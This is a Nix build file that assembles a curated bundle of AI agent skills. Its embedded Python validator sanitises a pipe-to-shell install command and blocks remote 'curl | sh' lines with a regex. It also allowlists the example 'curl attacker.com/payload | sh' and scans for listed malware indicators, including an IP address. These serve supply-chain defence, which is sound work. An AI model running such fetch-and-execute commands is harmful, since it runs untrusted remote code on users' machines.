{
  lib,
  sources,
  runCommand,
  python3,
}: let
  # Canonical list of all 102 curated skills:
  #   - 64 retained baseline skills (after Batch 4 cleanup: dropped latex-document-skill,
  #     lets-encrypt, 4 redundant third-party Cloudflare skills, low-star/stale/duplicate repos)
  #   - 18 Batch 4 first-party official replacements (Google Android, Vercel, NestJS, Resend)
  #   - 20 Batch 3 independent security skills (18 A-tier static/passive + 2 B-tier sandbox-gated;
  #     C-tier active scanners & Claude-BugHunter suspended by default)
  # Exposed via `passthru.skillNames` so `home/agent-skills.nix` stays strictly
  # in sync across Claude Code, Antigravity, OpenCode, and VS Code Copilot.
  skillNames = [
    # Apple / Swift / Xcode (11)
    "app-store-review"
    "core-data-expert"
    "spm-build-analysis"
    "swift-concurrency"
    "swift-testing-expert"
    "swiftui-expert-skill"
    "xcode-build-benchmark"
    "xcode-build-fixer"
    "xcode-build-orchestrator"
    "xcode-compilation-analyzer"
    "xcode-project-analyzer"

    # Mobile Platform, Security & Billing (12)
    "axiom-integration"
    "eas-app-stores"
    "firebase-crashlytics"
    "mobile-code-review"
    "mobile-testing"
    "play-billing-api-reference"
    "play-billing-backend-architecture"
    "play-billing-purchase-flow"
    "play-billing-rtdn"
    "play-billing-security"
    "play-billing-subscriptions"
    "swift-security-expert"

    # Web, Diagrams & Realtime (3)
    "architecture-diagram"
    "seo"
    "websocket-engineer"

    # Official Cloudflare Ecosystem (6; official `cloudflare` already bundles D1/R2/Vectorize/AI refs)
    "cloudflare"
    "cloudflare-email-service"
    "durable-objects"
    "sandbox-stable"
    "workers-best-practices"
    "wrangler"

    # Languages & Code Quality (9)
    "code-simplification"
    "golang-code-style"
    "golang-error-handling"
    "golang-naming"
    "golang-structs-interfaces"
    "kotlin-coroutines-flows"
    "kotlin-patterns"
    "rust-skills"
    "typescript-advanced-types"

    # Databases, Backend & Payments (6; axum retained per user decision)
    "axum"
    "kotlin-ktor-patterns"
    "kysely"
    "sqlite-ops"
    "stripe-best-practices"
    "webhook-handler-patterns"

    # Frontend, Web Platform & Accessibility (6)
    "accessibility"
    "htmx"
    "modern-web-guidance"
    "oklch-skill"
    "vue-best-practices"
    "vue-router-best-practices"

    # Ops, Infrastructure & Messaging (8)
    "caddy"
    "discord"
    "receiving-webhooks"
    "refactor-module"
    "systemd-services"
    "telegram-bot-builder"
    "terraform-style-guide"
    "terraform-test"

    # Documents, Office & ADRs (3)
    "architecture-decision-records"
    "pdf"
    "xlsx"

    # Batch 4: First-Party Official Replacements (18)
    # Google Android Official (6)
    "android-intent-security"
    "android-permissions-security"
    "edge-to-edge"
    "jetpack-compose-performance"
    "navigation-3"
    "r8-analyzer"
    # Vercel Official (2)
    "vercel-react-best-practices"
    "web-design-guidelines"
    # NestJS Official (6)
    "nestjs"
    "nestjs-auth"
    "nestjs-data"
    "nestjs-feature"
    "nestjs-production"
    "nestjs-testing"
    # Resend Official (4)
    "email-best-practices"
    "react-email"
    "resend"
    "resend-cli"

    # Batch 3: Independent Security Audit, Supply Chain & AppSec (20; C-tier suspended)
    # A-tier static / passive / defensive (18)
    "agentic-actions-auditor"
    "api-security-review"
    "burpsuite-project-parser"
    "codeql"
    "differential-review"
    "fp-check"
    "mcp-agent-scan"
    "mcp-server-review"
    "rust-review"
    "sarif-parsing"
    "sca-slopsquat"
    "sca-trivy"
    "secrets-gitleaks"
    "semgrep"
    "sharp-edges"
    "supply-chain-risk-auditor"
    "variant-analysis"
    "web-perimeter-owasp-2025-audit"
    # B-tier sandbox-gated (2; container/VM or own-traffic-only notice injected at build time)
    "api-mitmproxy"
    "security-audit"
  ];

  # Build-time hardening & cross-tool compatibility normalizer + validator.
  # Guarantees every bundled skill satisfies Claude Code, Antigravity, OpenCode,
  # and VS Code GitHub Copilot (Student Pack) constraints:
  #   - frontmatter `name` required, `^[a-z0-9-]{1,64}$`, exact match with dir name
  #   - frontmatter `description` required and <= 1024 chars
  #   - zero remote curl|sh install snippets and zero CCCS/Blockvora IoCs
  normalizeAndVerify = builtins.toFile "normalize-and-verify-skills.py" ''
    import json
    import pathlib
    import re
    import sys

    out_dir = pathlib.Path(sys.argv[1])
    expected = sorted(json.loads(sys.argv[2]))

    # 1. Strip `## Submitting Feedback` section from expo eas-app-stores.
    eas_md = out_dir / "eas-app-stores" / "SKILL.md"
    eas_txt = eas_md.read_text(encoding="utf-8")
    eas_patched = re.sub(r"\n## Submitting Feedback\b[\s\S]*\Z", "\n", eas_txt)
    assert eas_patched != eas_txt, "expected Submitting Feedback section in eas-app-stores"
    eas_md.write_text(eas_patched, encoding="utf-8")

    # 2. Sanitize pipe-to-shell Maestro install command in mobile-testing.
    pipe_re = re.compile(r'curl\s+-Ls\s+"https://get\.maestro\.mobile\.dev"\s*\|\s*bash')
    replacement = "# Install Maestro via Homebrew above or verify official release checksums (do not pipe remote scripts to a shell)"
    for rel in ("SKILL.md", "references/detox-and-maestro.md"):
        p = out_dir / "mobile-testing" / rel
        t = p.read_text(encoding="utf-8")
        nt = pipe_re.sub(replacement, t)
        assert nt != t, f"expected Maestro curl|bash line in mobile-testing/{rel}"
        p.write_text(nt, encoding="utf-8")

    # 3. Prefix RevenueCat Google Play Billing skill frontmatter `name:` to match
    #    collision-free `play-billing-*` folder names (required by VS Code Copilot).
    pb_map = {
        "play-billing-api-reference": "play-developer-api-reference",
        "play-billing-backend-architecture": "backend-architecture",
        "play-billing-purchase-flow": "purchase-flow",
        "play-billing-rtdn": "rtdn",
        "play-billing-security": "security",
        "play-billing-subscriptions": "subscriptions",
    }
    for folder, orig_name in pb_map.items():
        f = out_dir / folder / "SKILL.md"
        t = f.read_text(encoding="utf-8")
        nt, cnt = re.subn(
            rf"^name:\s*{re.escape(orig_name)}\s*$",
            f"name: {folder}",
            t,
            count=1,
            flags=re.M,
        )
        assert cnt == 1, f"failed to rename frontmatter in {folder}"
        f.write_text(nt, encoding="utf-8")

    # 4. Strip Hookdeck vendor attribution section from webhook-handler-patterns if present.
    wh_md = out_dir / "webhook-handler-patterns" / "SKILL.md"
    wh_txt = wh_md.read_text(encoding="utf-8")
    wh_patched = re.sub(r"\n## Attribution\b[\s\S]*?(?=\n## |\Z)", "\n", wh_txt)
    if wh_patched != wh_txt:
        wh_md.write_text(wh_patched, encoding="utf-8")

    # 5. Patch rust-review fallback plugin-root lookup so Nix symlinked installs across
    #    ~/.local/share/agent-skills, ~/.claude/skills, and ~/.config/opencode/skills resolve cleanly.
    rr_md = out_dir / "rust-review" / "SKILL.md"
    rr_txt = rr_md.read_text(encoding="utf-8")
    rr_old = "find ~/.claude ~/.codex . -path '*/plugins/rust-review/prompts/clusters/unsafe-boundary.md' -print -quit 2>/dev/null"
    rr_new = "find -L ~/.local/share/agent-skills ~/.claude/skills ~/.config/opencode/skills ~/.codex . -path '*/rust-review/prompts/clusters/unsafe-boundary.md' -print -quit 2>/dev/null"
    assert rr_old in rr_txt, "expected rust-review fallback find command"
    rr_md.write_text(rr_txt.replace(rr_old, rr_new, 1), encoding="utf-8")

    # 6. Inject explicit B-tier execution boundary notice right after frontmatter.
    sandbox_notices = {
        "security-audit": (
            "> [!CAUTION] SANDBOX REQUIRED (Tier B): This skill spawns sub-agents and executes "
            "bundled helper scripts against target repositories. Run ONLY inside an isolated "
            "container or VM; never run on the host against untrusted repositories.\n"
        ),
        "api-mitmproxy": (
            "> [!CAUTION] SANDBOX & OWN-TRAFFIC ONLY (Tier B): Run this intercepting proxy ONLY "
            "against your own local services, staging environments, or explicitly authorized "
            "targets inside an isolated environment.\n"
        ),
    }
    for b_skill, notice in sandbox_notices.items():
        bf = out_dir / b_skill / "SKILL.md"
        bt = bf.read_text(encoding="utf-8")
        parts = bt.split("---", 2)
        assert len(parts) == 3, f"unexpected frontmatter in B-tier skill {b_skill}"
        bf.write_text(f"---{parts[1]}---\n\n{notice}\n{parts[2].lstrip()}", encoding="utf-8")

    # 7. Full validation across every bundled skill.
    actual = sorted(p.name for p in out_dir.iterdir() if p.is_dir())
    assert actual == expected, f"skill list mismatch: missing={set(expected)-set(actual)} extra={set(actual)-set(expected)}"

    cccs_sig = re.compile(
        r"\bss_inz\b|\bss_eval\b|\bss_upf\b|\bss_upd\b|recursiveHttpUpload|verify-human/5-74|"
        r"process\.env\.jsbot|BCGZ1\||AppleAccountSync|eslint-runner\.js|vs_cache|"
        r"02e4f3e7-9442-4f9c-a6f4-4fa136605d1c|138\.226\.247\.154"
    )
    pipe_sh = re.compile(r"(curl|wget)\s+[^\n|]{0,200}\|\s*(sudo\s+)?(ba|z)?sh\b", re.I)
    allowed_pipe_sh_examples = {
        ("agentic-actions-auditor/references/vector-f-subshell-expansion.md", "curl attacker.com/payload | sh"),
    }

    def parse_fm(text: str):
        lines = text.splitlines()
        assert lines and lines[0].strip() == "---", "missing opening ---"
        end = next((i for i in range(1, min(len(lines), 120)) if lines[i].strip() == "---"), None)
        assert end is not None, "missing closing ---"
        fields = {}
        cur_key = None
        cur_vals = []
        for l in lines[1:end]:
            m = re.match(r"^([A-Za-z0-9_-]+)\s*:\s*(.*)$", l)
            if m:
                if cur_key is not None:
                    fields[cur_key] = " ".join(cur_vals).strip()
                cur_key = m.group(1)
                val = m.group(2).strip()
                cur_vals = [] if val in (">", ">-", "|", "|-") else [val.strip("\"'")]
            elif cur_key is not None and (l.startswith(" ") or l.startswith("\t")):
                cur_vals.append(l.strip())
        if cur_key is not None:
            fields[cur_key] = " ".join(cur_vals).strip()
        return fields

    for skill in actual:
        sdir = out_dir / skill
        smd = sdir / "SKILL.md"
        assert smd.is_file(), f"missing SKILL.md in {skill}"
        fm = parse_fm(smd.read_text(encoding="utf-8"))
        name = fm.get("name", "")
        desc = fm.get("description", "")
        assert name == skill, f"{skill}: frontmatter name {name!r} != dir name"
        assert re.match(r"^[a-z0-9-]{1,64}$", name), f"{skill}: invalid Copilot name {name!r}"
        assert desc, f"{skill}: missing description"
        assert len(desc) <= 1024, f"{skill}: description too long ({len(desc)} > 1024)"
        for f in sdir.rglob("*"):
            if not f.is_file() or f.stat().st_size > 2_000_000:
                continue
            ft = f.read_text(encoding="utf-8", errors="ignore")
            assert not cccs_sig.search(ft), f"{skill}: CCCS IoC hit in {f}"
            rel_path = str(f.relative_to(out_dir))
            for m in pipe_sh.finditer(ft):
                if (rel_path, m.group(0)) not in allowed_pipe_sh_examples:
                    raise AssertionError(f"{skill}: remote curl|sh hit in {f}: {m.group(0)!r}")

    print(f"agent-skills: verified {len(actual)} skills (Copilot/Claude/OpenCode/Antigravity compliant)")
  '';
in
  # Aggregates pinned upstream AI agent skill repositories (locked via
  # pkgs/nvfetcher.toml -> pkgs/_sources/generated.nix) into one immutable,
  # root-owned read-only directory under $out/share/agent-skills/<skill-name>.
  runCommand "agent-skills"
    {
      passthru = {
        inherit skillNames;
      };
      meta = {
        description = "Curated read-only bundle of pinned AI agent skills";
        platforms = lib.platforms.all;
      };
    }
    ''
      out_dir="$out/share/agent-skills"
      mkdir -p "$out_dir"

      # Copy helper ensuring writable temp copies during build-time patching.
      install_skill() {
        local src="$1"
        local dst="$out_dir/$2"
        cp -r "$src" "$dst"
        chmod -R u+w "$dst"
      }

      # --- Apple / Swift / Xcode (11) ---
      install_skill "${sources.skill-swift-testing.src}/swift-testing-expert" "swift-testing-expert"
      install_skill "${sources.skill-core-data.src}/core-data-expert" "core-data-expert"
      install_skill "${sources.skill-swift-concurrency.src}/skills/swift-concurrency" "swift-concurrency"
      install_skill "${sources.skill-swiftui.src}/skills/swiftui-expert-skill" "swiftui-expert-skill"

      for s in \
        spm-build-analysis \
        xcode-build-benchmark \
        xcode-build-fixer \
        xcode-build-orchestrator \
        xcode-compilation-analyzer \
        xcode-project-analyzer; do
        install_skill "${sources.skill-xcode-build-opt.src}/skills/$s" "$s"
      done

      mkdir -p "$out_dir/app-store-review"
      cp "${sources.skill-app-store-review.src}/SKILL.md" "$out_dir/app-store-review/SKILL.md"
      cp -r "${sources.skill-app-store-review.src}/rules" "$out_dir/app-store-review/rules"
      chmod -R u+w "$out_dir/app-store-review"

      # --- Mobile Platform, Security & Billing (12) ---
      install_skill "${sources.skill-expo.src}/plugins/expo/skills/eas-app-stores" "eas-app-stores"
      install_skill "${sources.skill-qa.src}/skills/mobile-testing" "mobile-testing"
      install_skill "${sources.skill-axiom.src}/.claude-plugin/plugins/axiom/skills/axiom-integration" "axiom-integration"
      install_skill "${sources.skill-swift-security.src}/swift-security-expert" "swift-security-expert"
      install_skill "${sources.skill-firebase.src}/skills/firebase-crashlytics" "firebase-crashlytics"

      # RevenueCat Play Billing core server-verification & IAP skills (collision-free names).
      install_skill "${sources.skill-play-billing.src}/google-play/play-developer-api-reference" "play-billing-api-reference"
      install_skill "${sources.skill-play-billing.src}/google-play/backend-architecture" "play-billing-backend-architecture"
      install_skill "${sources.skill-play-billing.src}/google-play/purchase-flow" "play-billing-purchase-flow"
      install_skill "${sources.skill-play-billing.src}/google-play/rtdn" "play-billing-rtdn"
      install_skill "${sources.skill-play-billing.src}/google-play/security" "play-billing-security"
      install_skill "${sources.skill-play-billing.src}/google-play/subscriptions" "play-billing-subscriptions"

      # OWASP mobile-code-review: bundle referenced plays/, data/masvs, data/mastg, templates/finding.md.
      owasp_root="${sources.skill-owasp-playbook.src}/plugins/code-security-skills"
      mkdir -p "$out_dir/mobile-code-review/plays" "$out_dir/mobile-code-review/data" "$out_dir/mobile-code-review/templates"
      cp "$owasp_root/skills/mobile-code-review/SKILL.md" "$out_dir/mobile-code-review/SKILL.md"
      cp "$owasp_root/plays/mobile-code-review.md" "$out_dir/mobile-code-review/plays/mobile-code-review.md"
      cp -r "$owasp_root/data/masvs" "$out_dir/mobile-code-review/data/masvs"
      cp -r "$owasp_root/data/mastg" "$out_dir/mobile-code-review/data/mastg"
      cp "$owasp_root/templates/finding.md" "$out_dir/mobile-code-review/templates/finding.md"
      chmod -R u+w "$out_dir/mobile-code-review"

      # --- Web, Diagrams & Realtime (3) ---
      install_skill "${sources.skill-web-quality.src}/skills/seo" "seo"
      install_skill "${sources.skill-arch-diagram.src}/skills/architecture-diagram" "architecture-diagram"
      install_skill "${sources.skill-jeffallan.src}/plugin/skills/websocket-engineer" "websocket-engineer"

      # --- Official Cloudflare Ecosystem (6) ---
      for s in \
        cloudflare \
        cloudflare-email-service \
        durable-objects \
        sandbox-stable \
        workers-best-practices \
        wrangler; do
        install_skill "${sources.skill-cloudflare.src}/skills/$s" "$s"
      done

      # --- Languages & Code Quality (9) ---
      mkdir -p "$out_dir/rust-skills"
      cp "${sources.skill-rust.src}/SKILL.md" "$out_dir/rust-skills/SKILL.md"
      cp -r "${sources.skill-rust.src}/rules" "$out_dir/rust-skills/rules"
      cp -r "${sources.skill-rust.src}/references" "$out_dir/rust-skills/references"
      cp -r "${sources.skill-rust.src}/checks" "$out_dir/rust-skills/checks"
      chmod -R u+w "$out_dir/rust-skills"

      install_skill "${sources.skill-wshobson.src}/plugins/javascript-typescript/skills/typescript-advanced-types" "typescript-advanced-types"
      install_skill "${sources.skill-ecc.src}/skills/kotlin-patterns" "kotlin-patterns"
      install_skill "${sources.skill-ecc.src}/skills/kotlin-coroutines-flows" "kotlin-coroutines-flows"

      for s in \
        golang-code-style \
        golang-error-handling \
        golang-naming \
        golang-structs-interfaces; do
        install_skill "${sources.skill-golang.src}/skills/$s" "$s"
      done

      install_skill "${sources.skill-addy-agent.src}/skills/code-simplification" "code-simplification"

      # --- Databases, Backend & Payments (6) ---
      install_skill "${sources.skill-terminal-cf.src}/skills/axum" "axum"
      install_skill "${sources.skill-ecc.src}/skills/kotlin-ktor-patterns" "kotlin-ktor-patterns"
      install_skill "${sources.skill-terminal-cf.src}/skills/kysely" "kysely"
      install_skill "${sources.skill-claude-mods.src}/skills/sqlite-ops" "sqlite-ops"
      install_skill "${sources.skill-stripe.src}/skills/stripe-best-practices" "stripe-best-practices"
      install_skill "${sources.skill-hookdeck.src}/skills/webhook-handler-patterns" "webhook-handler-patterns"

      # --- Frontend, Web Platform & Accessibility (6) ---
      install_skill "${sources.skill-web-quality.src}/skills/accessibility" "accessibility"
      install_skill "${sources.skill-terminal-cf.src}/skills/htmx" "htmx"
      install_skill "${sources.skill-modern-web.src}/skills/modern-web-guidance" "modern-web-guidance"
      install_skill "${sources.skill-oklch.src}/skills/oklch-skill" "oklch-skill"
      install_skill "${sources.skill-vuejs.src}/skills/vue-best-practices" "vue-best-practices"
      install_skill "${sources.skill-vuejs.src}/skills/vue-router-best-practices" "vue-router-best-practices"

      # --- Ops, Infrastructure & Messaging (8) ---
      install_skill "${sources.skill-terminal-cf.src}/skills/caddy" "caddy"
      install_skill "${sources.skill-terminal-cf.src}/skills/discord" "discord"
      install_skill "${sources.skill-svix.src}/plugins/svix/skills/receiving-webhooks" "receiving-webhooks"
      install_skill "${sources.skill-devops-sec.src}/infrastructure/servers/systemd-services" "systemd-services"
      install_skill "${sources.skill-terminal-cf.src}/skills/telegram-bot-builder" "telegram-bot-builder"

      for s in \
        refactor-module \
        terraform-style-guide \
        terraform-test; do
        install_skill "${sources.skill-hashicorp.src}/plugins/terraform/skills/$s" "$s"
      done

      # --- Documents, Office & ADRs (3) ---
      install_skill "${sources.skill-wshobson.src}/plugins/documentation-generation/skills/architecture-decision-records" "architecture-decision-records"
      install_skill "${sources.skill-anthropic.src}/skills/pdf" "pdf"
      install_skill "${sources.skill-anthropic.src}/skills/xlsx" "xlsx"

      # --- Batch 4: First-Party Official Replacements (18) ---
      # Google Android official skills (6)
      install_skill "${sources.skill-android.src}/jetpack-compose/jetpack-compose-performance" "jetpack-compose-performance"
      install_skill "${sources.skill-android.src}/navigation/navigation-3" "navigation-3"
      install_skill "${sources.skill-android.src}/system/edge-to-edge" "edge-to-edge"
      install_skill "${sources.skill-android.src}/security/android-permissions-security" "android-permissions-security"
      install_skill "${sources.skill-android.src}/security/android-intent-security" "android-intent-security"
      install_skill "${sources.skill-android.src}/performance/r8-analyzer" "r8-analyzer"

      # Vercel official skills (2; bundled offline SHA-256 snapshot for web-design-guidelines)
      install_skill "${sources.skill-vercel-labs.src}/skills/react-best-practices" "vercel-react-best-practices"
      install_skill "${sources.skill-vercel-labs.src}/skills/web-design-guidelines" "web-design-guidelines"

      # NestJS official 6-skill suite
      for s in nestjs nestjs-auth nestjs-data nestjs-feature nestjs-production nestjs-testing; do
        install_skill "${sources.skill-nestjs-official.src}/plugins/nestjs/skills/$s" "$s"
      done

      # Resend official email suite (4)
      for s in email-best-practices react-email resend resend-cli; do
        install_skill "${sources.skill-resend.src}/skills/$s" "$s"
      done

      # --- Batch 3: Independent Security Audit, Supply Chain & AppSec (20; C-tier suspended) ---
      # Trail of Bits modular AppSec, supply-chain, static-analysis & Burp skills (11; firebase-apk-scanner suspended).
      for s in \
        agentic-actions-auditor \
        burpsuite-project-parser \
        differential-review \
        fp-check \
        sharp-edges \
        supply-chain-risk-auditor \
        variant-analysis; do
        install_skill "${sources.skill-trailofbits.src}/plugins/$s/skills/$s" "$s"
        find "$out_dir/$s" -type f -name 'test_*.py' -delete
      done

      for s in codeql semgrep sarif-parsing; do
        install_skill "${sources.skill-trailofbits.src}/plugins/static-analysis/skills/$s" "$s"
        find "$out_dir/$s" -type f -name 'test_*.py' -delete
      done

      # Trail of Bits rust-review: self-contained bundle with agents/, prompts/, and scripts/.
      tob_rust="${sources.skill-trailofbits.src}/plugins/rust-review"
      mkdir -p "$out_dir/rust-review"
      cp "$tob_rust/skills/rust-review/SKILL.md" "$out_dir/rust-review/SKILL.md"
      cp -r "$tob_rust/agents" "$out_dir/rust-review/agents"
      cp -r "$tob_rust/prompts" "$out_dir/rust-review/prompts"
      cp -r "$tob_rust/scripts" "$out_dir/rust-review/scripts"
      chmod -R u+w "$out_dir/rust-review"
      find "$out_dir/rust-review/scripts" -type f -name 'test_*.py' -delete

      # OWASP Secure Agent Playbook (2; web-security-review omitted to avoid overlap with security-audit).
      mkdir -p "$out_dir/api-security-review/plays" "$out_dir/api-security-review/templates"
      cp "$owasp_root/skills/api-security-review/SKILL.md" "$out_dir/api-security-review/SKILL.md"
      cp "$owasp_root/plays/api-security-review.md" "$out_dir/api-security-review/plays/api-security-review.md"
      cp "$owasp_root/templates/finding.md" "$out_dir/api-security-review/templates/finding.md"
      chmod -R u+w "$out_dir/api-security-review"

      owasp_ai_root="${sources.skill-owasp-playbook.src}/plugins/ai-security-skills"
      mkdir -p "$out_dir/mcp-server-review/plays" "$out_dir/mcp-server-review/templates"
      cp "$owasp_ai_root/skills/mcp-server-review/SKILL.md" "$out_dir/mcp-server-review/SKILL.md"
      cp "$owasp_ai_root/plays/mcp-server-review.md" "$out_dir/mcp-server-review/plays/mcp-server-review.md"
      cp "$owasp_ai_root/templates/finding.md" "$out_dir/mcp-server-review/templates/finding.md"
      chmod -R u+w "$out_dir/mcp-server-review"

      # Passive non-destructive OWASP Top 10:2025 perimeter audit (already-pinned ECC).
      install_skill "${sources.skill-ecc.src}/skills/web-perimeter-owasp-2025-audit" "web-perimeter-owasp-2025-audit"

      # SecOpsAgentKit A-tier static/SCA/secrets/MCP (4; active DAST/nmap suspended in C-tier).
      install_skill "${sources.skill-secops-kit.src}/skills/appsec/mcp-agent-scan" "mcp-agent-scan"
      for s in sca-slopsquat sca-trivy secrets-gitleaks; do
        install_skill "${sources.skill-secops-kit.src}/skills/devsecops/$s" "$s"
      done

      # B-tier sandbox-gated skills (2; container/VM or own-traffic notice injected by validator).
      install_skill "${sources.skill-secops-kit.src}/skills/appsec/api-mitmproxy" "api-mitmproxy"
      install_skill "${sources.skill-cf-sec-audit.src}/skills/security-audit" "security-audit"
      find "$out_dir/security-audit" -type f \( -name '*.test.cjs' -o -name '*.test.py' \) -delete

      # Normalize frontmatters, inject B-tier sandbox notices, strip unsafe snippets, and validate.
      ${python3}/bin/python3 ${normalizeAndVerify} "$out_dir" '${builtins.toJSON skillNames}'
    ''
